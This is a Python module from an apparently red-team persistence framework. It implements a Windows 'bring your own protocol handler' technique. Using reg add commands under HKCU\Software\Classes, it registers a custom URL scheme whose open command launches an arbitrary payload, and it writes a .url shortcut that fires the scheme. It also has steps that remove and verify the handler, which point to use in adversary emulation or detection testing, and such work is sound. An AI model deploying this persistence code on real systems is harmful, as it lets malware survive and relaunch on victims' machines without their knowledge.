"""Windows BYO protocol handler (HKCU\\Software\\Classes) persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import (
    SairentoTechnique,
    name_param,
    no_quotes_newlines,
    payload_param,
    require_regex,
)
from ...core.models import FileStep, Param, RemoveFileStep, ShellStep, Step

CLASSES_KEY = r"HKCU\Software\Classes"
PROTO_RE = r"^[A-Za-z0-9][A-Za-z0-9_-]{0,47}$"


class ProtocolHandlerTechnique(SairentoTechnique):
    id = "win-protocol-handler"
    name = "BYO Protocol Handler (HKCU)"
    platform = "windows"
    privilege = "user"
    difficulty = 2
    summary = (
        "Registers a custom URL protocol handler that launches the payload with the URL as %1, "
        "and drops a .url shortcut pointing at <protocol>://."
    )
    params = [
        name_param(),
        Param(
            "protocol",
            "Protocol name",
            default="sairento",
            help="URL scheme name, e.g. sairento -> sairento:// (letters, digits, - and _ only)",
            required=True,
            identity=True,
        ),
        payload_param(r"C:\Tools\payload.exe"),
        Param(
            "save_path",
            "Save .url path",
            default=r"%TEMP%\sairento.url",
            help="Path of the .url shortcut to create",
            required=True,
            identity=True,
        ),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        require_regex(
            params,
            "protocol",
            PROTO_RE,
            "parameter 'protocol' must start with a letter/digit and use only letters, digits, '-' or '_' (max 48)",
            errors,
        )
        errors.extend(no_quotes_newlines(params, ["payload", "save_path"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        proto = params["protocol"].strip()
        payload = params["payload"]
        save_path = params["save_path"].strip()
        # A generated .bat needs %%1 so cmd writes literal %1 into the registry value.
        arg = "%%1" if ctx is None else "%1"
        data = f'\\"{payload}\\" \\"{arg}\\"'
        base = f"{CLASSES_KEY}\\{proto}"
        return [
            ShellStep(
                f'reg add "{base}" /ve /t REG_SZ /d "URL:{proto} Protocol" /f',
                "Register protocol root",
            ),
            ShellStep(
                f'reg add "{base}" /v "URL Protocol" /t REG_SZ /d "" /f',
                "Mark as URL protocol",
            ),
            ShellStep(
                f'reg add "{base}\\shell\\open\\command" /ve /t REG_SZ /d "{data}" /f',
                "Set protocol open command",
            ),
            FileStep(
                save_path,
                f"[InternetShortcut]\r\nURL={proto}://\r\n",
                "Write protocol .url shortcut",
            ),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        proto = params["protocol"].strip()
        base = f"{CLASSES_KEY}\\{proto}"
        return [
            ShellStep(
                f'reg delete "{base}" /f >nul 2>&1',
                "Delete protocol handler registry key",
                ignore_error=True,
            ),
            RemoveFileStep(params["save_path"].strip(), "Remove protocol .url shortcut"),
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        proto = params["protocol"].strip()
        return [
            ShellStep(
                f'reg query "{CLASSES_KEY}\\{proto}\\shell\\open\\command" /ve >nul 2>&1',
                "Query protocol open command",
            )
        ]
